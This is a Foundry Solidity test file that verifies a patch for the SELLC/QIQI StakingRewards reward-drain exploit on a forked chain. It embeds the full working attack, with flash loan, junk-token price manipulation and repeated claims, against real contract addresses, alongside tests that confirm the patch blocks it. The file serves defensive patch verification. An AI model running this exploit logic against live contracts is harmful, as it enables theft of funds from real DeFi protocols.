// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the SELLC / QIQI StakingRewards claim drain (May 2023).
//
// The fix (patch/fix.diff): claim() requires token1 to be USDT or SELLC, the same
// allow-list stake() and sell() already enforce. A caller-minted TOKENA can no longer
// be the getAmountsOut path. The patched runtime in patch/runtime/<address>.hex is the
// patched source compiled with the on-chain contract's exact compiler settings; it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-05-SELLC02_exp --match-path test/SELLC02_patch.sol -vv

interface IStakingRewards {
    function stake(address token, address token1, address token2, address up, uint256 amount) external;
    function claim(address token, address token1) external;
    function infos(address token, address token1, address to)
        external
        view
        returns (uint256 coin, uint256 a, uint256 banOf, uint256 send, uint256 z, uint256 y, uint256 c);
}

contract SELLC02PatchTest is Test {
    IERC20 USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IERC20 SELLC = IERC20(0xa645995e9801F2ca6e2361eDF4c2A138362BADe4);
    IERC20 QIQI = IERC20(0x0B464d2C36d52bbbf3071B2b0FcA82032DCf656d);
    Uni_Pair_V3 Pair = Uni_Pair_V3(0x4B1aC1E4B828EBC81FcaC587BEf64e4aDd1dBCEc);
    Uni_Router_V2 Router = Uni_Router_V2(0xBDDFA43dbBfb5120738C922fa0212ef1E4a0850B);
    IUniswapV2Factory Factory = IUniswapV2Factory(0x2c37655f8D942f2411d9d85a5FE580C156305070);
    IStakingRewards StakingRewards = IStakingRewards(0xeaF83465025b4Bf9020fdF9ea5fB6e71dC8a0779);

    string constant PATCHED_RUNTIME = "patch/runtime/0xeaf83465025b4bf9020fdf9ea5fb6e71dc8a0779.hex";
    address constant UP = 0xa3aa817587556C023e78B2285D381C68CEe17069;

    TOKENA TokenA;
    Exploiter exploiter;
    Uni_Pair_V2 pair;
    address[] expoiterList;
    // The fork already has code at this test contract's first CREATE address, so every
    // helper is deployed with CREATE2 and the first salt whose address is empty.
    uint256 private saltNonce = 1;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 28_187_317);
        vm.label(address(USDT), "USDT");
        vm.label(address(QIQI), "QIQI");
        vm.label(address(SELLC), "SELLC");
        vm.label(address(Pair), "Pair");
        vm.label(address(Router), "Router");
        vm.label(address(StakingRewards), "StakingRewards");
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(address(StakingRewards), code);
    }

    function _salt() private returns (bytes32) {
        return keccak256(abi.encodePacked("SELLC02_patch", saltNonce++));
    }

    function _newExploiter() private returns (Exploiter e) {
        bytes32 initHash = keccak256(type(Exploiter).creationCode);
        for (uint256 i; i < 16; i++) {
            bytes32 salt = _salt();
            if (vm.computeCreate2Address(salt, initHash).code.length != 0) continue;
            e = new Exploiter{salt: salt}();
            return e;
        }
        revert("exploiter salt");
    }

    function _newTokenA() private returns (TOKENA t) {
        bytes32 initHash = keccak256(type(TOKENA).creationCode);
        for (uint256 i; i < 16; i++) {
            bytes32 salt = _salt();
            if (vm.computeCreate2Address(salt, initHash).code.length != 0) continue;
            t = new TOKENA{salt: salt}();
            return t;
        }
        revert("tokenA salt");
    }

    function _newHonest() private returns (HonestStaker u) {
        bytes32 initHash = keccak256(type(HonestStaker).creationCode);
        for (uint256 i; i < 16; i++) {
            bytes32 salt = _salt();
            if (vm.computeCreate2Address(salt, initHash).code.length != 0) continue;
            u = new HonestStaker{salt: salt}();
            return u;
        }
        revert("staker salt");
    }

    function _stakeFactory(uint256 amount) internal {
        address account;
        for (uint256 i; i < amount; i++) {
            exploiter = _newExploiter();
            expoiterList.push(address(exploiter));
            USDT.transfer(address(exploiter), 100 * 1e18);
            if (i == 0) {
                account = UP;
            } else {
                account = expoiterList[i - 1];
            }
            exploiter.stake(account);
        }
    }

    /// The DeFiHackLabs attack from test/SELLC02_exp.sol (10 stakes, flash, rigged pair, claims).
    function _attack() internal {
        deal(address(USDT), address(this), 1000 * 1e18);
        _stakeFactory(10);
        vm.warp(block.timestamp + 60 * 60);
        TokenA = _newTokenA();
        TokenA.mint(100);
        Pair.flash(address(this), 10_000 * 1e18, 0, new bytes(1));
    }

    function pancakeV3FlashCallback(uint256, uint256, bytes calldata) external {
        QIQI.approve(address(Router), QIQI.balanceOf(address(this)));
        TokenA.approve(address(Router), TokenA.balanceOf(address(this)));
        Router.addLiquidity(
            address(QIQI),
            address(TokenA),
            QIQI.balanceOf(address(this)),
            TokenA.balanceOf(address(this)),
            0,
            0,
            address(this),
            block.timestamp
        );
        for (uint256 i; i < expoiterList.length; i++) {
            Exploiter(expoiterList[i]).claim(address(TokenA));
        }
        pair = Uni_Pair_V2(Factory.getPair(address(QIQI), address(TokenA)));
        pair.approve(address(Router), pair.balanceOf(address(this)));
        Router.removeLiquidity(
            address(QIQI), address(TokenA), pair.balanceOf(address(this)), 0, 0, address(this), block.timestamp
        );
        QIQI.transfer(address(Pair), 10_100 * 1e18);
    }

    /// Control: the unpatched contract pays the attacker ~1,983 QIQI out of the reward reserve.
    function test_vulnerable_claimDrainsReserve() public {
        uint256 reserveBefore = QIQI.balanceOf(address(StakingRewards));
        _attack();
        uint256 profit = QIQI.balanceOf(address(this));
        uint256 reserveAfter = QIQI.balanceOf(address(StakingRewards));
        emit log_named_decimal_uint("vulnerable: attacker QIQI", profit, 18);
        emit log_named_decimal_uint("vulnerable: reserve lost", reserveBefore - reserveAfter, 18);
        assertGt(profit, 1900 ether, "vulnerable claim should drain QIQI");
        assertGt(reserveBefore - reserveAfter, profit, "reserve loss covers the attacker's QIQI");
    }

    /// The same attack reverts on the patched contract; the reserve is unchanged by the flash.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        deal(address(USDT), address(this), 1000 * 1e18);
        _stakeFactory(10);
        vm.warp(block.timestamp + 60 * 60);

        uint256 reserveBefore = QIQI.balanceOf(address(StakingRewards));
        uint256 attackerBefore = QIQI.balanceOf(address(this));
        TokenA = _newTokenA();
        TokenA.mint(100);
        vm.expectRevert(bytes(""));
        Pair.flash(address(this), 10_000 * 1e18, 0, new bytes(1));

        emit log_named_decimal_uint("patched: reserve QIQI", QIQI.balanceOf(address(StakingRewards)), 18);
        emit log_named_decimal_uint("patched: attacker QIQI", QIQI.balanceOf(address(this)), 18);
        assertEq(QIQI.balanceOf(address(StakingRewards)), reserveBefore, "reward reserve unchanged");
        assertEq(QIQI.balanceOf(address(this)), attackerBefore, "attacker received no QIQI");
        assertEq(attackerBefore, 0, "no QIQI before the reverted flash");
    }

    /// An honest stake still claims a SELLC-quoted reward; a junk token is refused.
    function test_patched_honestClaimPaysSpotReward() public {
        _applyPatch();
        HonestStaker user = _newHonest();
        deal(address(USDT), address(user), 100 ether);
        user.stake();
        vm.warp(block.timestamp + 60 * 60);

        TOKENA junk = _newTokenA();
        uint256 reserveBefore = QIQI.balanceOf(address(StakingRewards));
        vm.expectRevert(bytes(""));
        user.claim(address(junk));
        assertEq(QIQI.balanceOf(address(StakingRewards)), reserveBefore, "junk claim moves no QIQI");

        (uint256 coin,,,,,,) = StakingRewards.infos(address(QIQI), address(SELLC), address(user));
        emit log_named_decimal_uint("honest: infos coin", coin, 18);
        user.claim(address(SELLC));
        uint256 got = QIQI.balanceOf(address(user));
        uint256 reserveAfter = QIQI.balanceOf(address(StakingRewards));
        emit log_named_decimal_uint("honest: user QIQI", got, 18);
        emit log_named_decimal_uint("honest: reserve paid", reserveBefore - reserveAfter, 18);

        uint256 userShare = coin * 50 / 100;
        assertGt(coin, 0, "one hour of SELLC-quoted rewards is non-zero");
        assertEq(got, userShare, "user receives coin * 50 / 100");
        assertGt(reserveBefore - reserveAfter, got, "reserve also pays the referral");
        assertLt(reserveBefore - reserveAfter, 50 ether, "honest hour is not the 208 QIQI junk-token payout");
    }
}

contract HonestStaker {
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IERC20 constant SELLC = IERC20(0xa645995e9801F2ca6e2361eDF4c2A138362BADe4);
    IERC20 constant QIQI = IERC20(0x0B464d2C36d52bbbf3071B2b0FcA82032DCf656d);
    IStakingRewards constant STAKING = IStakingRewards(0xeaF83465025b4Bf9020fdF9ea5fB6e71dC8a0779);
    address constant UP = 0xa3aa817587556C023e78B2285D381C68CEe17069;

    function stake() external {
        USDT.approve(address(STAKING), 100 ether);
        STAKING.stake(address(QIQI), address(SELLC), address(USDT), UP, 100 ether);
    }

    function claim(address token1) external {
        STAKING.claim(address(QIQI), token1);
    }
}

contract Exploiter {
    IERC20 USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IERC20 QIQI = IERC20(0x0B464d2C36d52bbbf3071B2b0FcA82032DCf656d);
    IERC20 SELLC = IERC20(0xa645995e9801F2ca6e2361eDF4c2A138362BADe4);
    IStakingRewards StakingRewards = IStakingRewards(0xeaF83465025b4Bf9020fdF9ea5fB6e71dC8a0779);

    function stake(address account) external {
        USDT.approve(address(StakingRewards), USDT.balanceOf(address(this)));
        StakingRewards.stake(address(QIQI), address(SELLC), address(USDT), account, USDT.balanceOf(address(this)));
    }

    function claim(address token1) external {
        StakingRewards.claim(address(QIQI), token1);
        QIQI.transfer(msg.sender, QIQI.balanceOf(address(this)));
    }
}

contract TOKENA {
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    string public name = "TokenA";
    string public symbol = "TokenA";
    uint8 public decimals = 18;

    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);

    function transfer(address recipient, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[recipient] += amount;
        emit Transfer(msg.sender, recipient, amount);
        return true;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        emit Approval(msg.sender, spender, amount);
        return true;
    }

    function transferFrom(address sender, address recipient, uint256 amount) external returns (bool) {
        allowance[sender][msg.sender] -= amount;
        balanceOf[sender] -= amount;
        balanceOf[recipient] += amount;
        emit Transfer(sender, recipient, amount);
        return true;
    }

    function mint(uint256 amount) external {
        balanceOf[msg.sender] += amount;
        totalSupply += amount;
        emit Transfer(address(0), msg.sender, amount);
    }
}
